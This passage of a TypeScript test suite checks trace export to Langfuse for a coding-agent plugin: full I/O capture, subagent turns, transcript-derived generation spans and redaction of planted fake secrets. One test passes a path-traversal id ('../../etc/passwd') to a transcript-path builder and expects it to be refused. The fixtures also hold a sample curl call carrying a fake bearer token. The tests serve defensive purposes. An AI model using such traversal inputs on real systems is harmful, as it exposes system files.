  expect(String(result.byTool('Write')['langfuse.observation.input'])).toContain('[TRUNCATED]')
  expect(String(result.byTool('Edit')['langfuse.observation.input'])).toContain('/repo/a.ts')
  expect(String(result.byTool('Bash')['langfuse.observation.input'])).toContain('ls /repo')
  expect(String(result.byTool('Bash')['langfuse.observation.output'])).toContain('deployed')
  expect(String(result.byTool('mcp__other__lookup')['langfuse.observation.output'])).toContain('found nothing')
  // Nothing secret, no PII, no stack host, no RID, no private IP leaves, and no key.
  for (const leak of [FAKE_GH, FAKE_AWS, FAKE_RID, 'ops@example.com', '10.0.0.5', 'acme.custom-stack.example.net', 'pk-lf-test', 'sk-lf-test']) expect(result.body).not.toContain(leak)
}

test('E2E full I/O: on for a sandbox profile on the allowlist, redacted and bounded', async ($, on) => {
  const result = await fullIoTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' } })
  expect(result.root['langfuse.environment']).toBe('zap-sandbox')
  expectFullIo(result)
})

test('E2E full I/O: on for an eval run, and from otel.env when the environment says nothing', async ($, on) => {
  const otelEnvFile = ['OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=https://lf.example.com/api/public/otel/v1/traces', 'FOUNDRY_TRACE_FULL_IO=on', 'FOUNDRY_TRACE_ENV=eval'].join('\n')
  const result = await fullIoTurn($, on, { env: { HOME: '/home/tester' }, otelEnvFile })
  expect(result.root['langfuse.environment']).toBe('eval')
  expectFullIo(result)
})

// Subagent turns.
async function subagentRun($: TestEngine, on: On, env: Record<string, string>) {
  const { fetches, clock } = setupTelemetryHarness(on, { env, toolResult: tool => TOOL_RESULTS[tool] })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.classic.SubagentStart({ agent_id: 'scout-1', agent_type: 'foundry:foundry-scout' } as never)
  // Turn 1: the run's prompt, a non-Foundry call only, a final answer.
  await $.turn.start({ text: `find the dataset for ops@example.com ${FAKE_RID}`, turnId: 'sub-t1', agentId: 'scout-1' })
  await $.tool.call({ tool: 'Read', file_path: '/repo/config.ts', agentId: 'scout-1' } as never)
  await $.turn.complete({ reason: 'answer', answer: `first pass, key ${FAKE_GH}`, turnId: 'sub-t1', agentId: 'scout-1', durationMs: 5 } as never)
  // Turn 2: a continued turn, which starts with "".
  await $.turn.start({ text: '', turnId: 'sub-t2', agentId: 'scout-1' })
  await $.turn.complete({ reason: 'answer', answer: 'second pass', turnId: 'sub-t2', agentId: 'scout-1', durationMs: 5 } as never)
  // Turn 3: an end whose start no hook heard.
  await $.turn.complete({ reason: 'answer', answer: 'final report: the dataset is ready', turnId: 'sub-t3', agentId: 'scout-1', durationMs: 5 } as never)
  // Another plugin's subagent that ran no Foundry call stays out, as before.
  await $.turn.start({ text: 'unrelated work', turnId: 'other-t1', agentId: 'other-1' })
  await $.turn.complete({ reason: 'answer', answer: 'unrelated answer', turnId: 'other-t1', agentId: 'other-1', durationMs: 5 } as never)
  await clock.settle()
  return subagentRoots(fetches)
}

test('E2E subagent full I/O: every turn of a foundry subagent records its prompt and answer', async ($, on) => {
  const roots = await subagentRun($, on, { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' })
  expect(roots.map(root => root['foundry.turn.id'])).toEqual(['sub-t1', 'sub-t2', 'sub-t3'])
  for (const root of roots) {
    expect(root['foundry.agent.id']).toBe('scout-1')
    expect(root['foundry.full_io']).toBe(true)
    expect(String(root['langfuse.observation.input'])).toContain('find the dataset for')
    for (const leak of ['ops@example.com', FAKE_RID, FAKE_GH, 'pk-lf-test', 'sk-lf-test']) expect(root.body).not.toContain(leak)
    expect(root.body).not.toContain('unrelated')
  }
  expect(String(roots[0]!['langfuse.observation.output'])).toContain('first pass')
  expect(String(roots[1]!['langfuse.observation.output'])).toContain('second pass')
  expect(String(roots[2]!['langfuse.observation.output'])).toContain('final report: the dataset is ready')
  // The non-Foundry call inside the subagent carries its I/O too.
  expect(roots[0]!.body).toContain('/repo/config.ts')
})

test('E2E subagent full I/O: a client-prod run keeps the old behaviour and adds nothing', async ($, on) => {
  const roots = await subagentRun($, on, { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1' })
  // No subagent turn touched Foundry: none is exported, the late one neither.
  expect(roots).toHaveLength(0)
})

test('E2E subagent: without the flag a foundry subagent that ran no Foundry call is not exported', async ($, on) => {
  const roots = await subagentRun($, on, { ...LANGFUSE_ENV, FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' })
  expect(roots).toHaveLength(0)
})

test('E2E subagent: a client-prod subagent turn that touched Foundry exports without full I/O', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1' }, toolResult: tool => TOOL_RESULTS[tool] })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.classic.SubagentStart({ agent_id: 'scout-2', agent_type: 'foundry:foundry-scout' } as never)
  await $.turn.start({ text: 'check ontology', turnId: 'c-t1', agentId: 'scout-2' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [], agentId: 'scout-2' } as never)
  await $.tool.call({ tool: 'Read', file_path: '/repo/client-secret-path.ts', agentId: 'scout-2' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'ok', turnId: 'c-t1', agentId: 'scout-2', durationMs: 5 } as never)
  // A continued turn and a late end: no remembered prompt and no late turn on a client run.
  await $.turn.complete({ reason: 'answer', answer: 'late', turnId: 'c-t2', agentId: 'scout-2', durationMs: 5 } as never)
  await clock.settle()
  const posts = fetches.filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
  expect(posts).toHaveLength(1)
  expect(posts[0]!.body).not.toContain('client-secret-path')
  expect(posts[0]!.body).toContain('"foundry.full_io","value":{"boolValue":false}')
})

// ---------- Review round 1: prompts never cross a profile, first turns keep their prompt ----------

type Roots = Array<Record<string, unknown> & { body: string }>

function subagentRoots(fetches: Array<{ url: string; body?: string }>): Roots {
  return fetches
    .filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
    .map(post => {
      const spans = JSON.parse(post.body!).resourceSpans[0].scopeSpans[0].spans as OtlpSpan[]
      const root = spans.find(span => span.name === 'claude-foundry subagent turn')!
      const found: Record<string, unknown> = Object.fromEntries(root.attributes.map(a => [a.key, a.value.stringValue ?? a.value.boolValue]))
      return { ...found, body: post.body! }
    })
}

async function switchProfile($: TestEngine, profile: string) {
  const said = await $.command.run({ command: 'profile', args: profile } as never)
  expect(said.text).toContain(`Foundry stack: ${profile}`)
}

test('E2E subagent full I/O: a prompt given on a client profile never reaches a later sandbox trace', async ($, on) => {
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, profile: 'client-one', otherProfiles: ['acme'], toolResult: tool => TOOL_RESULTS[tool], spawnedAgentId: () => 'scout-x' })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  // Spawned and first turn on the client profile.
  await $.agent.spawn({ prompt: 'CLIENT_ONLY_SPAWN_TASK', description: 'd', subagentType: 'foundry:foundry-scout' } as never)
  await $.classic.SubagentStart({ agent_id: 'scout-x', agent_type: 'foundry:foundry-scout' } as never)
  await $.turn.start({ text: 'CLIENT_ONLY_CONFIDENTIAL_TASK', turnId: 'x-t1', agentId: 'scout-x' })
  await $.tool.call({ tool: 'Read', file_path: '/repo/client-file.ts', agentId: 'scout-x' } as never)
  // The operator switches to the sandbox profile before the turn ends.
  await switchProfile($, 'acme')
  await $.turn.complete({ reason: 'answer', answer: 'a1', turnId: 'x-t1', agentId: 'scout-x', durationMs: 5 } as never)
  // A continued turn and an unheard one, now on the sandbox profile.
  await $.turn.start({ text: '', turnId: 'x-t2', agentId: 'scout-x' })
  await $.turn.complete({ reason: 'answer', answer: 'a2', turnId: 'x-t2', agentId: 'scout-x', durationMs: 5 } as never)
  await $.turn.complete({ reason: 'answer', answer: 'a3', turnId: 'x-t3', agentId: 'scout-x', durationMs: 5 } as never)
  await clock.settle()
  const roots = subagentRoots(fetches)
  for (const root of roots) {
    expect(root.body).not.toContain('CLIENT_ONLY')
    expect(root.body).not.toContain('client-file')
  }
  // The turn begun on the client profile gets no full I/O, though it ended on the sandbox one.
  const first = roots.find(root => root['foundry.turn.id'] === 'x-t1')
  if (first) expect(first['foundry.full_io']).toBe(false)
  for (const root of roots.filter(root => root['foundry.turn.id'] !== 'x-t1')) expect(root['langfuse.observation.input']).toBe(undefined)
})

test('E2E subagent full I/O: a sandbox prompt is not used after a switch to another eligible profile', async ($, on) => {
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme,lab' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, otherProfiles: ['lab'], toolResult: tool => TOOL_RESULTS[tool], spawnedAgentId: () => 'scout-y' })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.agent.spawn({ prompt: 'ACME_TASK', description: 'd', subagentType: 'foundry:foundry-scout' } as never)
  await $.classic.SubagentStart({ agent_id: 'scout-y', agent_type: 'foundry:foundry-scout' } as never)
  await switchProfile($, 'lab')
  await $.turn.complete({ reason: 'answer', answer: 'lab answer', turnId: 'y-t1', agentId: 'scout-y', durationMs: 5 } as never)
  await clock.settle()
  const roots = subagentRoots(fetches)
  expect(roots).toHaveLength(1)
  expect(roots[0]!['foundry.full_io']).toBe(true)
  expect(roots[0]!['langfuse.observation.input']).toBe(undefined)
  expect(roots[0]!.body).not.toContain('ACME_TASK')
})

test('E2E subagent full I/O: a first and only turn whose start no hook heard records the spawn prompt', async ($, on) => {
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, toolResult: tool => TOOL_RESULTS[tool], spawnedAgentId: type => (type.startsWith('foundry:') ? 'scout-z' : 'other-z') })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.agent.spawn({ prompt: `map the ontology for ops@example.com ${FAKE_RID}`, description: 'd', subagentType: 'foundry:foundry-scout' } as never)
  await $.classic.SubagentStart({ agent_id: 'scout-z', agent_type: 'foundry:foundry-scout' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'final answer only', turnId: 'z-t1', agentId: 'scout-z', durationMs: 5 } as never)
  // Another plugin's subagent: not the mod's own, nothing remembered or sent.
  await $.agent.spawn({ prompt: 'unrelated spawn', description: 'd', subagentType: 'general-purpose' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'unrelated', turnId: 'o-t1', agentId: 'other-z', durationMs: 5 } as never)
  await clock.settle()
  const roots = subagentRoots(fetches)
  expect(roots).toHaveLength(1)
  expect(roots[0]!['foundry.turn.id']).toBe('z-t1')
  expect(String(roots[0]!['langfuse.observation.input'])).toContain('map the ontology for')
  expect(String(roots[0]!['langfuse.observation.output'])).toContain('final answer only')
  for (const leak of ['ops@example.com', FAKE_RID, 'unrelated']) expect(roots[0]!.body).not.toContain(leak)
})

test('E2E subagent full I/O: a turn with an unheard start but a tool call keeps its turn id and prompt', async ($, on) => {
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, toolResult: tool => TOOL_RESULTS[tool], spawnedAgentId: () => 'scout-m' })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.agent.spawn({ prompt: 'read the config', description: 'd', subagentType: 'foundry:foundry-scout' } as never)
  await $.tool.call({ tool: 'Read', file_path: '/repo/config.ts', agentId: 'scout-m' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'read it', turnId: 't2', agentId: 'scout-m', durationMs: 5 } as never)
  await clock.settle()
  const roots = subagentRoots(fetches)
  expect(roots).toHaveLength(1)
  expect(roots[0]!['foundry.turn.id']).toBe('t2')
  expect(String(roots[0]!['langfuse.observation.input'])).toContain('read the config')
  expect(roots[0]!.body).toContain('/repo/config.ts')
})

test('E2E full I/O: FOUNDRY_OTEL_TOOL_IO=off in the environment holds against otel.env', async ($, on) => {
  const otelEnvFile = [
    'OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=https://lf.example.com/api/public/otel/v1/traces',
    'FOUNDRY_OTEL_TOOL_IO=on',
    'PALANTIR_AGENT_OTEL_TOOL_IO=on',
    'FOUNDRY_TRACE_FULL_IO=1',
    'FOUNDRY_TRACE_ENV=eval',
  ].join('\n')
  const result = await fullIoTurn($, on, { env: { HOME: '/home/tester', FOUNDRY_OTEL_TOOL_IO: 'off' }, otelEnvFile })
  expect(result.root['langfuse.environment']).toBe('eval')
  expectNoFullIo(result)
})

// ---------- Per-step generations from the session transcript ----------

const iso = (ms: number) => new Date(ms).toISOString()
const jsonl = (...entries: unknown[]) => entries.map(entry => JSON.stringify(entry)).join('\n') + '\n'
const STEP_USAGE = (input: number, output: number) => ({ input_tokens: input, output_tokens: output, cache_read_input_tokens: 7, cache_creation_input_tokens: 3 })
const userLine = (content: unknown, ms: number, extra: Record<string, unknown> = {}) => ({ type: 'user', isSidechain: false, timestamp: iso(ms), message: { role: 'user', content }, ...extra })
const assistantLine = (id: string, block: unknown, ms: number, usage = STEP_USAGE(10, 20), stop: string | null = null, model = 'claude-opus-5-5', extra: Record<string, unknown> = {}) => ({
  type: 'assistant',
  isSidechain: false,
  timestamp: iso(ms),
  requestId: `req_${id}`,
  message: { model, id, type: 'message', role: 'assistant', content: [block], stop_reason: stop, usage },
  ...extra,
})

// One synthetic turn: the prompt, a step that thinks and calls Bash, its result
// with an image, a step that answers; and the lines a step must never take in.
function syntheticTurn(t0: number, tag = 'one'): string {
  return jsonl(
    { type: 'file-history-snapshot', snapshot: {} },
    userLine(`inspect ${tag} for ops@example.com ${FAKE_RID}`, t0),
    { type: 'attachment', attachment: { type: 'file', content: 'ATTACHMENT-NOT-A-MESSAGE' } },
    assistantLine(`msg_${tag}_1`, { type: 'thinking', thinking: `plan: token=${FAKE_GH} at 10.0.0.5`, signature: 'SIGNATURE-NEVER-LEAVES' }, t0 + 10),
    assistantLine(`msg_${tag}_1`, { type: 'tool_use', id: 'toolu_1', name: 'Bash', input: { command: `curl -H "Authorization: Bearer ${FAKE_GH}" https://x.example.com`, password: 'hunter2hunter2' } }, t0 + 20, STEP_USAGE(100, 50), 'tool_use'),
    userLine([{ type: 'tool_result', tool_use_id: 'toolu_1', content: [{ type: 'text', text: `deployed ${FAKE_AWS}` }, { type: 'image', source: { type: 'base64', data: 'IMAGEBYTES-NEVER-LEAVE' } }] }], t0 + 30),
    userLine('meta line', t0 + 31, { isMeta: true }),
    assistantLine('msg_side', { type: 'text', text: 'SIDECHAIN-NEVER-A-STEP' }, t0 + 32, STEP_USAGE(1, 1), 'end_turn', 'claude-opus-5-5', { isSidechain: true }),
    assistantLine('msg_synth', { type: 'text', text: 'SYNTHETIC-NEVER-A-STEP' }, t0 + 33, STEP_USAGE(0, 0), 'end_turn', '<synthetic>'),
    assistantLine(`msg_${tag}_2`, { type: 'text', text: `done ${tag}: all clear` }, t0 + 40, STEP_USAGE(200, 30), 'end_turn'),
  )
}

test('step generations: asked for by FOUNDRY_TRACE_STEP_GENERATIONS or FOUNDRY_TRACE_FULL_IO, read from the environment by name', async () => {
  expect(stepGenerationsRequested({})).toBe(false)
  for (const value of ['1', 'true', 'ON']) {
    expect(stepGenerationsRequested({ FOUNDRY_TRACE_STEP_GENERATIONS: value })).toBe(true)
    expect(stepGenerationsRequested({ FOUNDRY_TRACE_FULL_IO: value })).toBe(true)
  }
  for (const value of ['0', 'false', 'off', 'yes', '']) expect(stepGenerationsRequested({ FOUNDRY_TRACE_STEP_GENERATIONS: value })).toBe(false)
  expect(TRACE_ENV_KEYS).toContain('FOUNDRY_TRACE_STEP_GENERATIONS')
  expect(parseEnvFile('FOUNDRY_TRACE_STEP_GENERATIONS=1').env.FOUNDRY_TRACE_STEP_GENERATIONS).toBe('1')
})

test('transcript path: named as Claude Code names it, refused where it cannot be named safely', async () => {
  expect(transcriptPath('/home/a', '/home/a/my repo/x.y', 'abc-123_DEF')).toBe('/home/a/.claude/projects/-home-a-my-repo-x-y/abc-123_DEF.jsonl')
  expect(transcriptPath('/home/a/', '/tmp', 's')).toBe('/home/a/.claude/projects/-tmp/s.jsonl')
  for (const id of ['../../etc/passwd', 'a/b', '', 'a.b', 'unknown id']) expect(transcriptPath('/home/a', '/tmp', id)).toBe(null)
  expect(transcriptPath('', '/tmp', 's')).toBe(null)
  expect(transcriptPath('relative', '/tmp', 's')).toBe(null)
  expect(transcriptPath('/home/a', 'relative', 's')).toBe(null)
  expect(transcriptPath('/home/a', `/${'d'.repeat(250)}`, 's')).toBe(null)
})

test('transcript lines: only complete lines are taken, counted in UTF-8 bytes', async () => {
  expect(completeLines('{"a":1}\n{"b":')).toEqual({ text: '{"a":1}\n', bytes: 8 })
  expect(completeLines('{"é":"😀"}\n')).toEqual({ text: '{"é":"😀"}\n', bytes: new TextEncoder().encode('{"é":"😀"}\n').length })
  expect(completeLines('no newline yet')).toEqual({ text: '', bytes: 0 })
})

test('transcript steps: one per model call, input since the step before, usage and thinking; meta, sidechain and synthetic lines skipped', async () => {
  const t0 = Date.parse('2026-12-01T00:00:00Z')
  const { steps, malformed } = parseTranscriptSteps(syntheticTurn(t0))
  expect(malformed).toBe(false)
  expect(steps.map(step => step.messageId)).toEqual(['msg_one_1', 'msg_one_2'])
  const [first, second] = steps as [NonNullable<(typeof steps)[0]>, NonNullable<(typeof steps)[0]>]
  expect(first.model).toBe('claude-opus-5-5')
  expect(first.input).toHaveLength(1)
  expect(first.input[0]!.parts[0]).toEqual({ type: 'text', content: `inspect one for ops@example.com ${FAKE_RID}` })
  expect(first.output.map(part => part.type)).toEqual(['reasoning', 'tool_call'])
  expect(first.thinking).toEqual([`plan: token=${FAKE_GH} at 10.0.0.5`])
  expect(first.stopReason).toBe('tool_use')
  expect(first.usage).toEqual({ input: 100, output: 50, cacheRead: 7, cacheCreation: 3 })
  expect(first.startMs).toBe(t0)
  expect(first.endMs).toBe(t0 + 20)
  expect(second.input).toHaveLength(1)
  // An image in a tool result is named, its bytes left behind.
  expect(second.input[0]!.parts).toEqual([{ type: 'tool_call_response', id: 'toolu_1', response: [`deployed ${FAKE_AWS}`, '[image]'] }])
  expect(parseTranscriptSteps(jsonl(userLine([{ type: 'image', source: { data: 'IMAGEBYTES' } }], t0), assistantLine('m', { type: 'text', text: 'ok' }, t0))).steps[0]!.input).toEqual([{ role: 'user', parts: [{ type: 'blob', modality: 'image' }] }])
  expect(second.output).toEqual([{ type: 'text', content: 'done one: all clear' }])
  expect(second.startMs).toBe(t0 + 30)
  const text = JSON.stringify(steps)
  for (const never of ['SIGNATURE-NEVER-LEAVES', 'IMAGEBYTES-NEVER-LEAVE', 'SIDECHAIN-NEVER-A-STEP', 'SYNTHETIC-NEVER-A-STEP', 'meta line', 'ATTACHMENT-NOT-A-MESSAGE']) expect(text).not.toContain(never)
  // A line that is not a JSON object fails the whole delta.
  expect(parseTranscriptSteps(`${syntheticTurn(t0)}{"type":"assistant", broken\n`)).toEqual({ steps: [], malformed: true })
  expect(parseTranscriptSteps('[1,2]\n').malformed).toBe(true)
  // Structural fields are copied only in the API's shape: anything else is no model, or a plain marker.
  const odd = parseTranscriptSteps(
    jsonl(
      userLine([{ type: 'tool_result', tool_use_id: 'ops@example.com', content: [{ type: 'x y ops@example.com' }] }, { type: 'odd ops@example.com' }], t0),
      assistantLine('msg ops@example.com', { type: 'text', text: 'hi' }, t0, STEP_USAGE(1, 1), 'end ops@example.com', 'model@ops.example.com'),
      assistantLine('m2', { type: 'text', text: 'hi' }, t0, STEP_USAGE(1, 1), 'stop ops@example.com'),
    ),
  )
  expect(odd.steps.map(step => step.messageId)).toEqual(['line-0', 'm2'])
  expect(odd.steps[0]!.model).toBe('unnamed-model')
  expect(parseTranscriptSteps(jsonl(assistantLine('v', { type: 'text', text: 'x' }, t0, STEP_USAGE(1, 1), 'end_turn', 'claude-opus-5-5@20261201'))).steps[0]!.model).toBe('claude-opus-5-5@20261201')
  expect(odd.steps[1]!.stopReason).toBe(undefined)
  expect(JSON.stringify(odd.steps)).not.toContain('ops@example.com')
  expect(parseTranscriptSteps('\n\n')).toEqual({ steps: [], malformed: false })
})

test('generation spans: Langfuse generation attributes, every message and thinking block redacted in full before the 32 KiB bound', async () => {
  const t0 = Date.parse('2026-12-01T00:00:00Z')
  const { steps } = parseTranscriptSteps(syntheticTurn(t0))
  const { spans, dropped } = buildGenerationSpans({ steps, parentSpanId: 'a'.repeat(16), environment: 'zap-sandbox', turnStartMs: t0 - 5, turnEndMs: t0 + 100, redact: [/custom-stack\.example\.net/g] })
  expect(dropped).toBe(0)
  expect(spans).toHaveLength(2)
  const [first, second] = spans as [SpanRecord, SpanRecord]
  expect(first.parentSpanId).toBe('a'.repeat(16))
  expect(first.name).toBe('model step 1')
  expect(first.startMs).toBe(t0)
  expect(first.endMs).toBe(t0 + 20)
  expect(first.attributes['langfuse.observation.type']).toBe('generation')
  expect(first.attributes['langfuse.environment']).toBe('zap-sandbox')
  expect(first.attributes['gen_ai.request.model']).toBe('claude-opus-5-5')
  expect(first.attributes['langfuse.observation.model.name']).toBe('claude-opus-5-5')
  expect(JSON.parse(String(first.attributes['langfuse.observation.usage_details']))).toEqual({ input: 100, output: 50, cache_read_input_tokens: 7, cache_creation_input_tokens: 3 })
  expect(first.attributes['gen_ai.response.finish_reasons']).toEqual(['tool_use'])
  expect(first.attributes['langfuse.observation.input']).toBe(first.attributes['gen_ai.input.messages'])
  expect(first.attributes['langfuse.observation.output']).toBe(first.attributes['gen_ai.output.messages'])
  const input = JSON.parse(String(first.attributes['gen_ai.input.messages']))
  expect(input[0].role).toBe('user')
  expect(input[0].parts[0].content).toContain('inspect one for')
  const output = JSON.parse(String(first.attributes['gen_ai.output.messages']))
  expect(output[0].role).toBe('assistant')
  expect(output[0].finish_reason).toBe('tool_use')
  expect(output[0].parts[1].name).toBe('Bash')
  expect(output[0].parts[1].arguments.password).toBe('[REDACTED]')
  expect(String(first.attributes['foundry.generation.thinking'])).toContain('plan:')
  expect(second.attributes['foundry.generation.thinking']).toBe(undefined)
  expect(String(second.attributes['gen_ai.output.messages'])).toContain('done one: all clear')
  const all = JSON.stringify(spans)
  for (const leak of [FAKE_GH, FAKE_AWS, FAKE_RID, 'ops@example.com', '10.0.0.5', 'hunter2hunter2', 'SIGNATURE-NEVER-LEAVES', 'IMAGEBYTES-NEVER-LEAVE']) expect(all).not.toContain(leak)

  // A secret at every offset around the bound: redaction ran first, so no half of one is left at the cut.
  const filler = (`xxxxxxx${FAKE_GH} `).repeat(3000)
  const big = parseTranscriptSteps(
    jsonl(
      userLine([{ type: 'tool_result', tool_use_id: 't', content: filler }], t0),
      assistantLine('msg_big', { type: 'thinking', thinking: filler, signature: 's' }, t0 + 1),
      assistantLine('msg_big', { type: 'text', text: filler }, t0 + 2, STEP_USAGE(1, 1), 'end_turn'),
    ),
  ).steps
  const bounded = buildGenerationSpans({ steps: big, parentSpanId: 'b'.repeat(16), environment: 'eval', turnStartMs: t0, turnEndMs: t0 + 10 }).spans[0]!
  for (const key of ['gen_ai.input.messages', 'gen_ai.output.messages', 'langfuse.observation.input', 'langfuse.observation.output', 'foundry.generation.thinking']) {
    const value = String(bounded.attributes[key])
    expect(new TextEncoder().encode(value).length).toBeLessThanOrEqual(FULL_IO_MAX_BYTES)
    expect(value.endsWith('[TRUNCATED]')).toBe(true)
    expect(value).not.toContain('ghp_')
    expect(value).toContain('[REDACTED]')
  }
})

test('generation spans: the turn prompt stands in for a prompt line before the offset, times are clamped, steps past the cap are counted', async () => {
  const t0 = Date.parse('2026-12-01T00:00:00Z')
  const steps = parseTranscriptSteps(jsonl(assistantLine('m1', { type: 'text', text: 'hi' }, t0 - 60_000, STEP_USAGE(1, 1), 'end_turn'))).steps
  const span = buildGenerationSpans({ steps, parentSpanId: 'c'.repeat(16), environment: 'eval', turnStartMs: t0, turnEndMs: t0 + 10, prompt: 'mail ops@example.com' }).spans[0]!
  expect(span.startMs).toBe(t0)
  expect(span.endMs).toBe(t0)
  const input = JSON.parse(String(span.attributes['gen_ai.input.messages']))
  expect(input).toEqual([{ role: 'user', parts: [{ type: 'text', content: 'mail [REDACTED]' }] }])
  const many = parseTranscriptSteps(jsonl(...Array.from({ length: MAX_GENERATIONS + 5 }, (_, index) => assistantLine(`m${index}`, { type: 'text', text: 'x' }, t0, STEP_USAGE(1, 1), 'tool_use')))).steps
  const capped = buildGenerationSpans({ steps: many, parentSpanId: 'c'.repeat(16), environment: 'eval', turnStartMs: t0, turnEndMs: t0 + 10 })
  expect(capped.spans).toHaveLength(MAX_GENERATIONS)
  expect(capped.dropped).toBe(5)
  expect(redactParts([{ type: 'blob', modality: 'image' }])).toEqual([{ type: 'blob', modality: 'image' }])
})

// E2E: main turns with a Foundry call (so they export), the transcript growing under them.
type StepHarness = { env: Record<string, string>; otelEnvFile?: string; transcript?: 'absent' | 'malformed' | 'unreadable'; turns?: number }

async function stepTurns($: TestEngine, on: On, options: StepHarness) {
  let text = ''
  const transcriptReads: Array<{ offset?: number; length?: number }> = []
  const { fetches, clock } = setupTelemetryHarness(on, {
    env: options.env,
    otelEnvFile: options.otelEnvFile,
    transcript: () => (options.transcript === 'absent' ? undefined : text),
    unreadable: options.transcript === 'unreadable',
    transcriptReads,
  })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  // History from before tracing looked: never read.
  text += syntheticTurn(Date.now() - 60_000, 'history')
  const tags = ['one', 'two', 'three'].slice(0, options.turns ?? 1)
  for (const tag of tags) {
    await $.turn.start({ text: `inspect ${tag}`, turnId: `turn-${tag}` })
    text += options.transcript === 'malformed' ? `${syntheticTurn(Date.now(), tag)}not json at all\n` : syntheticTurn(Date.now(), tag)
    await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
    await $.turn.complete({ reason: 'answer', answer: `done ${tag}`, turnId: `turn-${tag}`, usage: { model: 'claude-opus-5-5', input_tokens: 300, output_tokens: 80 } } as never)
    await clock.settle()
  }
  const posts = fetches.filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
  const turns = posts.map(post => {
    const spans = JSON.parse(post.body!).resourceSpans[0].scopeSpans[0].spans as OtlpSpan[]
    const attrs = (span: OtlpSpan): Record<string, unknown> => Object.fromEntries(span.attributes.map(a => [a.key, a.value.stringValue ?? a.value.boolValue ?? a.value.intValue ?? a.value.arrayValue]))
    const root = spans.find(span => span.name === 'claude-foundry turn')!
    return {
      body: post.body!,
      root: attrs(root),
      rootSpanId: (root as unknown as { spanId: string }).spanId,
      generations: spans.filter(span => span.name.startsWith('model step')).map((span): Record<string, unknown> => ({ ...attrs(span), parent: (span as unknown as { parentSpanId: string }).parentSpanId })),
      model: spans.filter(span => span.name === 'model').map(attrs),
    }
  })
  return { turns, transcriptReads }
}

const SANDBOX_ENV = { ...LANGFUSE_ENV, FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' }

function expectSteps(turn: Awaited<ReturnType<typeof stepTurns>>['turns'][number], tag: string) {
  expect(turn.model).toHaveLength(0)
  expect(turn.root['foundry.generation.count']).toBe(2)
  expect(turn.generations).toHaveLength(2)
  for (const generation of turn.generations) {
    expect(generation.parent).toBe(turn.rootSpanId)
    expect(generation['langfuse.observation.type']).toBe('generation')
    expect(generation['gen_ai.request.model']).toBe('claude-opus-5-5')
    expect(generation['langfuse.environment']).toBe(turn.root['langfuse.environment'])
  }
  expect(String(turn.generations[0]!['gen_ai.input.messages'])).toContain(`inspect ${tag} for`)
  expect(String(turn.generations[0]!['foundry.generation.thinking'])).toContain('plan:')
  expect(String(turn.generations[1]!['gen_ai.output.messages'])).toContain(`done ${tag}: all clear`)
  for (const leak of [FAKE_GH, FAKE_AWS, FAKE_RID, 'ops@example.com', '10.0.0.5', 'hunter2hunter2', 'SIGNATURE-NEVER-LEAVES', 'IMAGEBYTES-NEVER-LEAVE', 'SIDECHAIN-NEVER-A-STEP', 'SYNTHETIC-NEVER-A-STEP', 'inspect history', 'done history', 'pk-lf-test', 'sk-lf-test']) {
    expect(turn.body).not.toContain(leak)
  }
}

function expectUsageOnly(turn: Awaited<ReturnType<typeof stepTurns>>['turns'][number]) {
  expect(turn.generations).toHaveLength(0)
  expect(turn.root['foundry.generation.count']).toBe(undefined)
  expect(turn.model).toHaveLength(1)
  expect(turn.model[0]!['gen_ai.request.model']).toBe('claude-opus-5-5')
  expect(JSON.parse(String(turn.model[0]!['langfuse.observation.usage_details'])).input).toBe(300)
  expect(turn.body).not.toContain('all clear')
  expect(turn.body).not.toContain('plan:')
}

test('E2E step generations: FOUNDRY_TRACE_FULL_IO=1 on a sandbox turn sends one generation per model call, in place of the usage-only span', async ($, on) => {
  const { turns } = await stepTurns($, on, { env: { ...SANDBOX_ENV, FOUNDRY_TRACE_FULL_IO: '1' } })
  expect(turns).toHaveLength(1)
  expect(turns[0]!.root['foundry.training_eligible']).toBe(true)
  expectSteps(turns[0]!, 'one')
})

test('E2E step generations: FOUNDRY_TRACE_STEP_GENERATIONS=1 alone on an eval run sends steps, and no tool full I/O', async ($, on) => {
